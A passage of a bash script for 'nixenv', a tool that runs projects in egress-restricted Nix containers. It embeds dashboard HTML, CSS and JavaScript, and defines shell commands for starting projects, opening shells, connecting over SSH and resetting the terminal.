          <tr><td>update</td><td>Refresh flake.lock, then rebuild the shared toolchain.</td><td><pre class="ex">nixenv update</pre></td></tr>
          <tr><td>gc [--dry-run]<span class="opt">--dry-run</span></td><td>Garbage-collect the store: old generations and unreachable paths.</td><td><pre class="ex">nixenv gc --dry-run</pre></td></tr>
          <tr><td>status</td><td>Context, store volume and profile state.</td><td><pre class="ex">nixenv status</pre></td></tr>
          <tr><td>github-token<span class="opt">--status  --clear</span></td><td>Optional token so Nix avoids GitHub&#x27;s anonymous rate limit.</td><td><pre class="ex">nixenv github-token --status</pre></td></tr>
          <tr><td>clean</td><td>Delete the store volume (every shared package).</td><td><pre class="ex">nixenv clean</pre></td></tr>
          <tr><td>install · uninstall</td><td>Copy this script onto your PATH as nixenv, or remove it.</td><td><pre class="ex">./nixenv.sh install</pre></td></tr>
          <tr><td>--help · --version</td><td>Full reference in the terminal, and the version.</td><td><pre class="ex">nixenv --help</pre></td></tr>
        </tbody>
      </table>
    </div>
    <div class="ref-group">
      <h3>Project settings — ~/.nixenv/projects/&lt;project&gt;/</h3>
      <table class="ref files">
        <thead><tr><th>file</th><th>what it holds</th></tr></thead>
        <tbody>
          <tr><td>allowed_hosts</td><td>egress hosts, one per line (allow appends)</td></tr>
          <tr><td>ssh_hosts</td><td>hosts reachable on port 22; empty = none</td></tr>
          <tr><td>accept-from</td><td>projects allowed to reach this one through the proxy; * = all</td></tr>
          <tr><td>unrestricted</td><td>present = egress restriction off (restrict … off)</td></tr>
          <tr><td>ports</td><td>extra published ports (expose appends)</td></tr>
          <tr><td>limits</td><td>memory=/cpus= limits for the container (limits writes it)</td></tr>
          <tr><td>hosts.extra</td><td>extra /etc/hosts lines (host appends)</td></tr>
          <tr><td>extra-parameters</td><td>engine flags passed verbatim to the container&#x27;s run</td></tr>
          <tr><td>env</td><td>KEY=VALUE environment variables, set in the project and deploy containers</td></tr>
          <tr><td>deploy_hosts</td><td>extra egress hosts for deploy only</td></tr>
          <tr><td>capture</td><td>capture directions (capture … on writes it)</td></tr>
        </tbody>
      </table>
    </div>
  </section>

  <section id="new-project">
    <div class="sec-head">
      <div class="sec-no">03 · New project</div>
      <div>
        <h2>Bring an existing project in</h2>
        <p>The shared toolbox has no language runtimes: each project brings its
          own with a <code>flake.nix</code>, built into its own profile.</p>
      </div>
    </div>
    <p class="honest"><b>Build on the host</b> A project container cannot build
      its flake: the Nix store is mounted <b>read-only</b> and no container gets the
      engine socket. Edit <code>flake.nix</code> anywhere (inside the container
      too, it lives in the app volume), then run <code>nixenv build &lt;project&gt;</code>
      in a terminal on the host. A throwaway builder container does the work and
      the project picks the new profile up on its next start.</p>
    <p class="honest"><b>No root, ever</b> Everything in the container runs as the
      <code>app</code> user, with your host uid: no <code>sudo</code>, no root
      password, every capability dropped, no privilege escalation. So
      <code>apt-get install</code> cannot work. Tools come from the flake; quick
      personal installs go to <code>~/.local/bin</code> (<code>pip --user</code>,
      <code>pipx</code>, a downloaded binary), first on PATH. Services listen on
      any port, 80 included, without root.</p>
    <ol class="steps">
      <li><b>Create the project from its repository.</b> The code is cloned into the
        project's app volume, and the forge host is allowed out.
        <pre class="ex">nixenv init shop git@github.com:me/shop.git</pre></li>
      <li><b>Add a <code>flake.nix</code> at the repo root</b>: the runtime and its
        language server, services as <code>sv/&lt;name&gt;/run</code> files, and a
        startup hook for first-run setup. Start from this model and commit it,
        so the whole team shares the toolchain.
        <details class="model">
          <summary><code>flake.nix</code> · the model (same as <code>templates/flake.nix</code>)</summary>
          <button class="copy" type="button" data-copy="model-flake" hidden>Copy</button>
          <pre id="model-flake">
NIXENV_DASHBOARD_HTML
  dashboard_model_flake | html_escape
  cat <<'NIXENV_DASHBOARD_HTML_2'
</pre>
        </details></li>
      <li><b>Build it, from the host.</b> Only <code>flake.nix</code> and <code>flake.lock</code>
        are copied. If the flake lives in a folder or references local files, pass
        <code>--dir</code> once (it is remembered).
        <pre class="ex">nixenv build shop
nixenv build shop --dir=nix</pre></li>
      <li><b>Allow what setup downloads.</b> Egress is restricted by default; a
        refused host shows up as <code>TCP_DENIED</code> in <code>egress</code>.
        <pre class="ex">nixenv allow shop registry.npmjs.org
nixenv egress shop</pre></li>
      <li><b>Start it and get in.</b> The service answers on
        <code>https://shop-3000.nixenv.localhost/</code>; its card above shows the
        ports actually listening.
        <pre class="ex">nixenv start shop
nixenv ssh shop</pre></li>
      <li><b>Iterate.</b> After editing the flake, <code>build</code> again, then
        <code>stop</code> and <code>start</code>. Without touching the flake, the repo can
        also declare <code>.nixenv/sv/&lt;name&gt;/run</code> (services),
        <code>.nixenv/hooks.sh</code> (startup hook) and <code>.nixenv/home/</code>
        (dotfiles, applied by <code>sync-home</code>).</li>
    </ol>
  </section>

  <noscript><p class="honest"><b>No script</b> This page renders status.json with
    JavaScript. In a terminal: <code>nixenv ps</code>.</p></noscript>
</main>

<footer>
  <div class="sheet">
    <span>nixenv · refreshed by <code>ps</code>, <code>run</code>, <code>stop</code>, <code>proxy up</code></span>
    <span><code>nixenv ps --watch</code> keeps this page live</span>
    <span id="age">Drawn to no particular scale.</span>
  </div>
</footer>
</body>
</html>
NIXENV_DASHBOARD_HTML_2
}

dashboard_css() {
  cat <<'NIXENV_DASHBOARD_CSS'
/* Two sheets, as in docs/index.html: drafting paper (light) and blueprint (dark). */
:root {
  --paper: #f4f1e8; --paper-2: #ebe6d6; --ink: #1b2a4a; --ink-soft: #4a5873;
  --line: #1d4ed8; --line-soft: rgba(29, 78, 216, .16); --grid: rgba(29, 78, 216, .07);
  --accent: #d9480f; --ok: #2b8a3e; --code-bg: #1b2a4a; --code-ink: #e9eef9;
  --serif: "Iowan Old Style", "Palatino Linotype", Palatino, "Book Antiqua", Georgia, serif;
  --mono: ui-monospace, "SF Mono", "JetBrains Mono", Menlo, Consolas, "Liberation Mono", monospace;
  --sans: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
  color-scheme: light;
}
:root[data-sheet="blueprint"] {
  --paper: #0f2f5c; --paper-2: #0c2750; --ink: #e6efff; --ink-soft: #a9bfe3;
  --line: #9cc3ff; --line-soft: rgba(156, 195, 255, .22); --grid: rgba(156, 195, 255, .09);
  --accent: #ffb86b; --ok: #8ce99a; --code-bg: #081d3d; --code-ink: #e6efff;
  color-scheme: dark;
}
* { box-sizing: border-box; }
body {
  margin: 0; background-color: var(--paper); color: var(--ink); font: 16px/1.55 var(--sans);
  background-image:
    linear-gradient(var(--grid) 1px, transparent 1px), linear-gradient(90deg, var(--grid) 1px, transparent 1px),
    linear-gradient(var(--grid) 1px, transparent 1px), linear-gradient(90deg, var(--grid) 1px, transparent 1px);
  background-size: 120px 120px, 120px 120px, 24px 24px, 24px 24px;
  transition: background-color .5s, color .5s;
}
a { color: var(--line); text-underline-offset: 3px; }
a:hover { color: var(--accent); }
code, kbd, pre { font-family: var(--mono); font-size: .88em; }
:not(pre) > code { background: var(--line-soft); padding: .1em .35em; border-radius: 3px; overflow-wrap: anywhere; }
.sheet { max-width: 1160px; margin: 0 auto; padding: 0 16px; }

/* Title block */
.frame {
  position: sticky; top: 0; z-index: 10; backdrop-filter: blur(6px);
  background: color-mix(in srgb, var(--paper) 88%, transparent); border-bottom: 1.5px solid var(--ink);
}
.frame .sheet { display: flex; align-items: stretch; }
.frame .cell {
  padding: 10px 16px; border-right: 1px solid var(--line-soft);
  font: 11px/1.3 var(--mono); letter-spacing: .08em; text-transform: uppercase; color: var(--ink-soft);
}
.frame .cell b { display: block; color: var(--ink); font-size: 13px; letter-spacing: .04em; }
.frame .brand b { font-size: 16px; text-transform: none; letter-spacing: 0; }
.frame nav { margin-left: auto; display: flex; align-items: center; gap: 8px; padding-left: 12px; }
.frame nav a { font: 12px var(--mono); text-decoration: none; color: var(--ink-soft); padding: 6px 8px; border-radius: 4px; }
.frame nav a:hover { color: var(--ink); background: var(--line-soft); }
html { scroll-behavior: smooth; scroll-padding-top: 64px; }
#filter {
  font: 12px var(--mono); color: var(--ink); background: var(--paper); width: 12em;
  border: 1px solid var(--line-soft); border-radius: 4px; padding: 6px 8px;
}
#filter:focus { outline: 2px solid var(--accent); outline-offset: 0; }
.toggle {
  font: 11px var(--mono); text-transform: uppercase; letter-spacing: .08em; cursor: pointer;
  background: none; border: 1px solid var(--ink); color: var(--ink); padding: 6px 10px; border-radius: 999px;
}
.toggle:hover { background: var(--ink); color: var(--paper); }
@media (max-width: 820px) {
  .frame .cell:not(.brand) { display: none; }
  #filter { width: 8em; }
}

/* Hero */
.hero { padding: 48px 0 28px; }
.eyebrow {
  font: 12px var(--mono); letter-spacing: .14em; text-transform: uppercase; color: var(--accent);
  display: inline-flex; align-items: center; gap: 10px;
}
.eyebrow::before { content: ""; width: 28px; height: 1.5px; background: currentColor; }
h1 { font: 400 clamp(34px, 5vw, 56px)/1.05 var(--serif); letter-spacing: -.02em; margin: 14px 0 14px; }
h1 em { font-style: italic; color: var(--line); }
.lede { font-size: 18px; color: var(--ink-soft); max-width: 40em; margin: 0; }
.lede strong { color: var(--ink); }

/* Status strip: the drawing's legend */
.strip { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); border: 1.5px solid var(--ink); background: var(--paper); margin: 8px 0 18px; }
.strip > div { padding: 12px 16px; border-right: 1px solid var(--line-soft); }
.strip > div:last-child { border-right: 0; }
.strip span { display: block; font: 11px var(--mono); letter-spacing: .1em; text-transform: uppercase; color: var(--ink-soft); }
.strip b { font: 600 15px var(--mono); }
.good { color: var(--ok); } .bad { color: var(--accent); }

/* Sections */
section { padding: 36px 0 56px; border-top: 1.5px solid var(--ink); }
.sec-head { display: grid; grid-template-columns: 120px 1fr; gap: 24px; margin-bottom: 26px; }
@media (max-width: 720px) { .sec-head { grid-template-columns: 1fr; gap: 6px; } }
.sec-no { font: 12px var(--mono); letter-spacing: .12em; text-transform: uppercase; color: var(--accent); padding-top: 10px; }
h2 { font: 400 clamp(28px, 4vw, 38px)/1.1 var(--serif); margin: 0 0 8px; }
.sec-head p { margin: 0; color: var(--ink-soft); max-width: 44em; }

/* Project cards: pinned sheets */
/* One project per line; inside, ports + services + notes | the survey. */
.rooms { display: grid; grid-template-columns: 1fr; gap: 24px; }
.pin .cols { display: grid; grid-template-columns: 1fr 1fr; gap: 0 32px; }
.pin .cols > * { min-width: 0; }
@media (max-width: 760px) { .pin .cols { grid-template-columns: 1fr; } }
.pin .head { display: flex; flex-wrap: wrap; align-items: baseline; gap: 4px 16px; margin-bottom: 4px; }
.pin .head .sub { margin-bottom: 0; }
.pin {
  border: 1.5px solid var(--ink); background: var(--paper); padding: 18px 18px 14px; position: relative;
  box-shadow: 5px 5px 0 var(--line-soft); min-width: 0;
}
.pin.off { opacity: .72; box-shadow: none; border-style: dashed; }
.pin { scroll-margin-top: 16px; }
.pin.focus { border-color: var(--accent); box-shadow: 5px 5px 0 var(--accent); opacity: 1; }
.pin .permalink { color: inherit; text-decoration: none; }
.pin .permalink:hover { text-decoration: underline; }
.pin::after {
  content: attr(data-tag); position: absolute; top: -11px; right: 14px; background: var(--paper);
  border: 1.5px solid var(--accent); color: var(--accent); font: 10px var(--mono); letter-spacing: .1em;
  text-transform: uppercase; padding: 2px 8px; border-radius: 999px;
}
.pin.running::after { border-color: var(--ok); color: var(--ok); }
.pin h3 { margin: 0 0 2px; font: 600 17px var(--mono); overflow-wrap: anywhere; }
.pin .sub { font: 11px var(--mono); letter-spacing: .06em; color: var(--ink-soft); text-transform: uppercase; }
.label { font: 11px var(--mono); letter-spacing: .1em; text-transform: uppercase; color: var(--ink-soft); margin: 12px 0 4px; }
.doors { list-style: none; margin: 0; padding: 0; }
.doors li { display: flex; gap: 10px; align-items: baseline; padding: 6px 0; border-bottom: 1px dashed var(--line-soft); min-width: 0; }
.doors .port { font: 600 14px var(--mono); min-width: 4.2em; }
.doors .proc { font: 12px var(--mono); color: var(--ink-soft); min-width: 0; overflow-wrap: anywhere; }
.doors a { margin-left: auto; font: 12px var(--mono); white-space: nowrap; }
.doors .lo { margin-left: auto; font: 11px var(--mono); color: var(--ink-soft); }
.chips { display: flex; flex-wrap: wrap; gap: 6px; }
.chip { font: 12px var(--mono); border: 1px solid var(--line-soft); border-radius: 999px; padding: 2px 9px; }
.chip::before { content: "●"; margin-right: 6px; color: var(--ok); }
.chip.down::before { color: var(--accent); }
.none { font: 12px var(--mono); color: var(--ink-soft); }
.notes { margin: 12px 0 0; padding: 0; list-style: none; }
.notes li { border-left: 3px solid var(--accent); padding: 3px 0 3px 10px; margin: 6px 0; font-size: 14px; color: var(--ink-soft); overflow-wrap: anywhere; }
.honest { margin: 0 0 16px; padding: 12px 16px; border: 1.5px dashed var(--accent); font-size: 15px; color: var(--ink-soft); }
.honest b { color: var(--accent); font: 12px var(--mono); letter-spacing: .1em; text-transform: uppercase; margin-right: 8px; }
.empty { color: var(--ink-soft); font: 14px var(--mono); }

/* The survey (debug details): a room schedule, always shown */
.schedule { width: 100%; border-collapse: collapse; margin-top: 2px; font-size: 13px; table-layout: fixed; }
.schedule th, .schedule td { text-align: left; padding: 6px 4px; border-bottom: 1px solid var(--line-soft); vertical-align: top; }
.schedule th { font: 11px var(--mono); letter-spacing: .06em; text-transform: uppercase; color: var(--ink-soft); width: 34%; font-weight: 400; }
.schedule td { font-family: var(--mono); font-size: 12px; overflow-wrap: anywhere; }
.schedule td .n { color: var(--ink-soft); }

/* New project: numbered steps + the collapsed model flake */
.steps { margin: 0 0 24px; padding-left: 1.4em; max-width: 52em; }
.steps li { margin: 0 0 14px; color: var(--ink-soft); }
.steps li b { color: var(--ink); }
.steps pre.ex, .model pre {
  margin: 6px 0 0; background: var(--code-bg); color: var(--code-ink); padding: 6px 8px;
  font: 12px/1.55 var(--mono); white-space: pre-wrap; overflow-wrap: anywhere;
}
.model { border: 1.5px solid var(--ink); background: var(--paper); }
.model summary { cursor: pointer; padding: 10px 12px; font: 13px var(--mono); }
.model[open] summary { border-bottom: 1px solid var(--line-soft); }
.model { margin-top: 10px; position: relative; }
.model pre { margin: 0; padding: 12px; white-space: pre; overflow-x: auto; max-height: 70vh; overflow-y: auto; }
.model .copy {
  position: absolute; top: 6px; right: 8px; font: 12px var(--mono); cursor: pointer;
  border: 1px solid var(--ink); background: var(--paper); color: var(--ink); padding: 4px 10px;
}
.model .copy:hover { background: var(--line-soft); }

/* Commands: the command reference, a schedule per group */
.ref-group { margin: 0 0 30px; }
.ref-group h3 { font: 600 12px var(--mono); letter-spacing: .12em; text-transform: uppercase; color: var(--accent); margin: 0 0 10px; }
.ref { width: 100%; border-collapse: collapse; border: 1.5px solid var(--ink); background: var(--paper); table-layout: fixed; }
.ref th, .ref td { text-align: left; padding: 10px 12px; border-bottom: 1px solid var(--line-soft); vertical-align: top; }
.ref thead th {
  font: 11px var(--mono); letter-spacing: .1em; text-transform: uppercase; color: var(--ink-soft);
  background: var(--paper-2); border-bottom: 1.5px solid var(--ink); font-weight: 400;
}
.ref td:first-child { font: 600 13px var(--mono); width: 34%; overflow-wrap: anywhere; }
.ref td:nth-child(2) { font-size: 14px; color: var(--ink-soft); }
.ref td:nth-child(3) { width: 34%; }
.ref.files td:first-child { width: 30%; }
.ref .opt { display: block; margin-top: 4px; font: 12px/1.5 var(--mono); color: var(--ink-soft); font-weight: 400; }
.ref pre.ex {
  margin: 0; background: var(--code-bg); color: var(--code-ink); padding: 6px 8px;
  font: 12px/1.55 var(--mono); white-space: pre-wrap; overflow-wrap: anywhere;
}
.ref tbody tr:hover td { background: var(--line-soft); }
@media (max-width: 760px) {
  .ref thead { display: none; }
  .ref, .ref tbody, .ref tr, .ref td { display: block; width: auto !important; }
  .ref tr { border-bottom: 1px solid var(--line-soft); padding: 6px 0; }
  .ref td { border: 0; padding: 4px 12px; }
}

footer { border-top: 1.5px solid var(--ink); padding: 24px 0 48px; font: 12px var(--mono); color: var(--ink-soft); }
footer .sheet { display: flex; flex-wrap: wrap; gap: 16px; justify-content: space-between; }
@media (prefers-reduced-motion: reduce) {
  *, *::before, *::after { transition: none !important; }
  html { scroll-behavior: auto; }
}
NIXENV_DASHBOARD_CSS
}

dashboard_js() {
  cat <<'NIXENV_DASHBOARD_JS'
(function () {
  "use strict";
  var root = document.documentElement;
  var NAME = /^[a-zA-Z0-9_-]+$/, HOST = /^[a-zA-Z0-9.-]+$/, PORT = /^[0-9]{1,5}$/;
  var data = null, filter = "";

  /* ── Paper / blueprint (remembered per browser, best effort) ─────────── */
  var toggle = document.getElementById("sheetToggle");
  function setSheet(s) {
    if (s === "blueprint") root.setAttribute("data-sheet", "blueprint");
    else root.removeAttribute("data-sheet");
    toggle.textContent = s === "blueprint" ? "Paper" : "Blueprint";
  }
  var saved = null;
  try { saved = window.localStorage.getItem("nixenv-sheet"); } catch (e) { saved = null; }
  var dark = window.matchMedia && window.matchMedia("(prefers-color-scheme: dark)").matches;
  setSheet(saved || (dark ? "blueprint" : "paper"));
  toggle.addEventListener("click", function () {
    var s = root.getAttribute("data-sheet") === "blueprint" ? "paper" : "blueprint";
    setSheet(s);
    try { window.localStorage.setItem("nixenv-sheet", s); } catch (e) { /* private window */ }
  });

  /* ── DOM helpers: text only, never markup ─────────────────────────────── */
  function el(tag, cls, text) {
    var e = document.createElement(tag);
    if (cls) e.className = cls;
    if (text !== undefined && text !== null) e.textContent = String(text);
    return e;
  }
  function add(parent) {
    for (var i = 1; i < arguments.length; i++) if (arguments[i]) parent.appendChild(arguments[i]);
    return parent;
  }
  function clear(e) { while (e.firstChild) e.removeChild(e.firstChild); }
  function list(a) { return Array.isArray(a) ? a : []; }

  // Proxy URL of <project>-<port>, rebuilt from validated parts only.
  function portUrl(name, port) {
    if (!data || !NAME.test(name) || !PORT.test(String(port)) || !HOST.test(String(data.domain))) return null;
    var sfx = String(data.https_port) === "443" || !PORT.test(String(data.https_port)) ? "" : ":" + data.https_port;
    return "https://" + name + "-" + port + "." + data.domain + sfx + "/";
  }

  // The mitmweb UI of a captured project, pre-filtered to it. Never with the
  // token: it is the UI password and status.json is not secret (NET-05).
  function captureUrl(name) {
    if (!data || !NAME.test(name) || !HOST.test(String(data.domain))) return null;
    var sfx = String(data.https_port) === "443" || !PORT.test(String(data.https_port)) ? "" : ":" + data.https_port;
    return "https://" + name + "-mitm." + data.domain + sfx + "/#/flows?s=~comment%20" + name;
  }

  function ago(iso) {
    var t = Date.parse(iso);
    if (isNaN(t)) return null;
    return Math.max(0, Math.round((Date.now() - t) / 1000));
  }
  function human(s) {
    if (s === null) return "—";
    if (s < 60) return s + "s ago";
    if (s < 3600) return Math.round(s / 60) + " min ago";
    return Math.round(s / 3600) + " h ago";
  }

  /* ── Rendering ─────────────────────────────────────────────────────────── */
  function cell(label, value, cls) {
    var d = el("div");
    add(d, el("span", null, label), el("b", cls, value));
    return d;
  }

  function renderStrip() {
    var strip = document.getElementById("strip");
    clear(strip);
    var ps = list(data.projects), running = 0;
    ps.forEach(function (p) { if (p.state === "running") running++; });
    add(strip,
      cell("projects", running + " running / " + ps.length),
      cell("proxy", data.proxy && data.proxy.running ? "running" : "stopped", data.proxy && data.proxy.running ? "good" : "bad"),
      cell("egress", data.egress && data.egress.running ? "running" : "stopped", data.egress && data.egress.running ? "good" : null),
      cell("tls", data.proxy && data.proxy.tls === "mkcert" ? "mkcert" : "caddy internal"),
      cell("domain", "*." + data.domain));
    var g = document.getElementById("globalNotes");
    clear(g);
    list(data.warnings).forEach(function (w) {
      var p = el("p", "honest");
      add(p, el("b", null, "Note"), document.createTextNode(w));
      g.appendChild(p);
    });
  }

  function row(tbody, label, value) {
    var tr = el("tr");
    var td = el("td");
    if (value === null || value === undefined || value === "" || (Array.isArray(value) && !value.length)) {
      add(td, el("span", "n", "—"));
    } else if (Array.isArray(value)) {
      td.textContent = value.join(" ");
    } else if (value.nodeType) {
      td.appendChild(value);
    } else {
      td.textContent = String(value);
    }
    add(tr, el("th", null, label), td);
    tbody.appendChild(tr);
  }

  function card(p) {
    var on = p.state === "running";
    var c = el("article", "pin" + (on ? " running" : " off"));
    // #project-<name> links here (name already checked against NAME).
    c.id = "project-" + p.name;
    if (location.hash === "#" + c.id) c.className += " focus";
    c.setAttribute("data-tag", p.state + (p.restricted ? " · restricted" : " · open"));
    var link = el("a", "permalink", p.name);
    link.setAttribute("href", "#" + c.id);
    add(c, add(el("div", "head"), add(el("h3"), link),
      el("div", "sub", (p.restricted ? "egress restricted" : "unrestricted") +
        (p.ssh_port ? " · ssh " + p.ssh_port : "") + (p.capture ? " · capturing " + p.capture : ""))));
    // Left: open doors, services, notes. Right: the survey. Stacked on a phone.
    var left = el("div"), right = el("div");
    add(c, add(el("div", "cols"), left, right));

    if (on) {
      add(left, el("div", "label", "Open doors"));
      var doors = list(p.listening);
      if (!doors.length) {
        // status.json times are UTC; 'started' carries no zone of its own.
        var up = p.started ? ago(p.started + "Z") : null;
        add(left, el("div", "none", up !== null && up < 180
          ? "starting (" + human(up).replace(" ago", "") + ") — services may not listen yet; re-checked shortly"
          : "no port listening"));
      }
      else {
        var ul = el("ul", "doors");
        doors.forEach(function (d) {
          var li = el("li");
          add(li, el("span", "port", ":" + d.port), el("span", "proc", d.proc === "-" ? "" : d.proc));
          var url = d.bind === "loopback" ? null : portUrl(p.name, d.port);
          if (url) {
            var a = el("a", null, p.name + "-" + d.port + " ↗");
            a.href = url; a.rel = "noopener noreferrer"; a.target = "_blank";
            li.appendChild(a);
          } else {
            li.appendChild(el("span", "lo", "127.0.0.1 only"));
          }
          ul.appendChild(li);
        });
        left.appendChild(ul);
      }
      var svcs = list(p.services).filter(function (s) { return s.name !== "sshd" && s.name.indexOf("proxy-relay-") !== 0; });
      if (svcs.length) {
        add(left, el("div", "label", "Services"));
        var chips = el("div", "chips");
        svcs.forEach(function (s) {
          chips.appendChild(el("span", "chip" + (s.state === "run" ? "" : " down"), s.name + (s.state === "run" ? "" : " · " + s.state)));
        });
        left.appendChild(chips);
      }
    } else {
      add(left, el("div", "none", "not running — nixenv start " + p.name));
    }

    var cap = p.restricted && p.capture ? captureUrl(p.name) : null;
    if (cap) {
      add(left, el("div", "label", "Capture · " + p.capture));
      var cl = el("ul", "doors"), li = el("li");
      add(li, el("span", "port", "mitm"), el("span", "proc", "needs the token from: nixenv capture " + p.name + " web"));
      var ca = el("a", null, p.name + "-mitm ↗");
      ca.href = cap; ca.rel = "noopener noreferrer"; ca.target = "_blank";
      add(cl, add(li, ca));
      left.appendChild(cl);
    }

    var notes = list(p.warnings);
    if (notes.length) {
      var nl = el("ul", "notes");
      notes.forEach(function (n) { nl.appendChild(el("li", null, n)); });
      left.appendChild(nl);
    }

    add(right, el("div", "label", "Survey"));
    var t = el("table", "schedule"), tb = el("tbody");
    row(tb, "state", p.state + (p.started ? " since " + p.started.replace("T", " ") + " UTC" : ""));
    row(tb, "egress", p.restricted ? "restricted (squid allowlist)" : "unrestricted — direct internet");
    if (p.restricted) {
      row(tb, "allowed_hosts", list(p.allowed_hosts));
      row(tb, "ssh_hosts", p.ssh_hosts === null ? "every allowed host" : (list(p.ssh_hosts).length ? p.ssh_hosts : "none (port 22 closed)"));
    }
    row(tb, "accept-from", list(p.accept_from).length ? p.accept_from : "itself only");
    row(tb, "capture", p.capture || "off");
    row(tb, "declared ports", list(p.declared_ports));
    row(tb, "deploy_hosts", p.deploy_hosts ? p.deploy_hosts + " host(s) — not listed here" : "");
    row(tb, "ssh port", p.ssh_port ? "127.0.0.1:" + p.ssh_port : "");
    row(tb, "extra parameters", list(p.extra_parameters));
    add(t, tb); right.appendChild(t);
    return c;
  }

  function renderRooms() {
    var rooms = document.getElementById("rooms");
    clear(rooms);
    var ps = list(data.projects).filter(function (p) {
      return typeof p.name === "string" && NAME.test(p.name) && (!filter || p.name.toLowerCase().indexOf(filter) !== -1);
    });
    ps.sort(function (a, b) {
      var ra = a.state === "running" ? 0 : 1, rb = b.state === "running" ? 0 : 1;
      return ra - rb || (a.name < b.name ? -1 : a.name > b.name ? 1 : 0);
    });
    if (!ps.length) {
      rooms.appendChild(el("p", "empty", filter ? "No project matches “" + filter + "”." : "No projects yet — nixenv init <project>"));
      return;
    }
    ps.forEach(function (p) { rooms.appendChild(card(p)); });
    if (pendingScroll) focusHash();
  }

  // #project-<name>: scroll to that card once per navigation (not on every
  // 5 s re-render, which would yank the page back while reading).
  var pendingScroll = true;
  function focusHash() {
    var m = /^#project-([a-zA-Z0-9_-]+)$/.exec(location.hash);
    var t = m && document.getElementById("project-" + m[1]);
    if (!m) { pendingScroll = false; return; }
    if (!t) return;   // not in this survey (yet): try again on the next render
    pendingScroll = false;
    t.scrollIntoView({ block: "start" });
  }
  window.addEventListener("hashchange", function () {
    pendingScroll = true;
    if (data) renderRooms();
  });

  function renderAge() {
    if (!data) return;
    var s = ago(data.generated);
    document.getElementById("generated").textContent = human(s);
    document.getElementById("age").textContent = s !== null && s > 120
      ? "Stale survey — run nixenv ps (or ps --watch) to refresh."
      : "Drawn to no particular scale.";
  }

  function render() {
    document.getElementById("rev").textContent = data.version || "—";
    document.getElementById("engine").textContent = data.engine || "—";
    renderStrip(); renderRooms(); renderAge();
  }

  var last = "";
  function load() {
    fetch("status.json", { cache: "no-store" })
      .then(function (r) { if (!r.ok) throw new Error("HTTP " + r.status); return r.text(); })
      .then(function (txt) {
        if (txt !== last) { last = txt; data = JSON.parse(txt); render(); }
        else renderAge();
      })
      .catch(function (e) {
        if (data) return renderAge();
        var rooms = document.getElementById("rooms");
        clear(rooms);
        rooms.appendChild(el("p", "empty", "status.json could not be read (" + e.message + ") — run nixenv ps."));
      });
  }

  document.getElementById("filter").addEventListener("input", function (e) {
    filter = String(e.target.value || "").trim().toLowerCase();
    if (data) renderRooms();
  });
  // Copy buttons: hidden without JS; copy the text of the element they name.
  Array.prototype.forEach.call(document.querySelectorAll("button.copy"), function (b) {
    var src = document.getElementById(b.getAttribute("data-copy"));
    if (!src) return;
    b.hidden = false;
    b.addEventListener("click", function () {
      var done = function (msg) {
        b.textContent = msg;
        setTimeout(function () { b.textContent = "Copy"; }, 1500);
      };
      var selectIt = function () {
        var r = document.createRange(); r.selectNodeContents(src);
        var sel = window.getSelection(); sel.removeAllRanges(); sel.addRange(r);
        done("Selected — press Ctrl/Cmd-C");
      };
      if (navigator.clipboard && window.isSecureContext) {
        navigator.clipboard.writeText(src.textContent).then(function () { done("Copied"); }, selectIt);
      } else selectIt();
    });
  });

  load();
  setInterval(load, 5000);
})();
NIXENV_DASHBOARD_JS
}

# =============================================================================
# up — build (if needed) then run a project
#   usage: up <project>
# =============================================================================
cmd_up() {
  require_engine
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 up <project>"
  if store_is_populated 2>/dev/null; then
    ok "Store already populated — skipping build"
  else
    cmd_build
  fi
  cmd_run "$@"
}

# =============================================================================
# shell — interactive zsh inside the running service container (via docker exec)
# =============================================================================
cmd_shell() {
  require_engine
  local name="${1:-}"; [ -n "$name" ] || die "usage: $0 shell <project>"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac

  local cname appmnt; cname="$(container_name "$name")"
  appmnt="$(project_app_mount "$name")"
  container_running "$cname" || cmd_run "$name"

  # No -u: the container already runs as our uid, so exec inherits it. (Passing
  # -u app would need 'app' resolvable in the daemon's view of /etc/passwd, which
  # a bind-mounted passwd isn't, reliably.)
  local rc=0
  "$ENGINE" exec -it -w "$appmnt" \
    -e HOME="/home/$APP_USER" -e TERM="${TERM:-xterm-256color}" \
    "$cname" "$PROFILE/bin/zsh" -l || rc=$?
  terminal_reset   # the session may have died mid-app (see terminal_reset)
  return "$rc"
}

# =============================================================================
# ssh — SSH into the running service container on its assigned port
# =============================================================================
cmd_ssh() {
  require_engine
  local name="${1:-}"; [ -n "$name" ] || die "usage: $0 ssh <project>"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac

  command -v ssh >/dev/null 2>&1 || die "host 'ssh' client not found"
  local cname port; cname="$(container_name "$name")"
  container_running "$cname" || cmd_run "$name"
  port="$(project_port "$name")"
  sleep 1   # give sshd a moment to come up on first start
  log "Connecting to '$name' on port $port"
  local pdir; pdir="$(project_dir "$name")"
  ensure_project_ssh_key "$pdir"
  # Not exec: when the session dies mid-app (proxy recreated, container
  # stopped), whatever ran inside never switches its terminal modes back off.
  local rc=0
  ssh -p "$port" -i "$pdir/ssh/id_ed25519" -o IdentitiesOnly=yes \
    -o StrictHostKeyChecking=yes -o HostKeyAlias="$(ssh_host_alias "$name")" \
    -o UserKnownHostsFile="$pdir/ssh/known_hosts" \
    "$APP_USER@127.0.0.1" || rc=$?
  terminal_reset
  return "$rc"
}

# Undo the terminal modes a full-screen app (zmx, nvim, Claude Code) turns on
# and only turns off when it exits cleanly: mouse reporting (else every scroll
# prints "64;65;57M" in the host shell), bracketed paste, the alternate screen,
# a hidden cursor. Harmless when they are already off. TTY only.
terminal_reset() {
  if [ -t 1 ]; then
    printf '\033[?1000l\033[?1002l\033[?1003l\033[?1005l\033[?1006l\033[?1015l\033[?2004l\033[?1049l\033[?25h'
  fi
  if [ -t 0 ]; then stty sane 2>/dev/null || true; fi
}

# =============================================================================
# deploy — a THROWAWAY container to deploy from, holding your forwarded agent.
#   usage: deploy <project> [--agent=<socket>|--no-agent] [-- <command>…]
#          deploy <project> allow <host>…   add to <project>/deploy_hosts
#          deploy <project> hosts           show what deploy can reach
#          deploy <project> log [-f]        its egress log
#          deploy <project> stop            remove a leftover deploy container
# =============================================================================
# The dev container is where untrusted code (and Claude) runs, so the agent is
# never forwarded there. The deploy container:
#   * mounts the app volume read-write (a release edits, commits and pushes
#     there) and nothing else of the dev container's state: no home volume, no
#     Claude profile. Same tools as the dev container. From the HOST side it
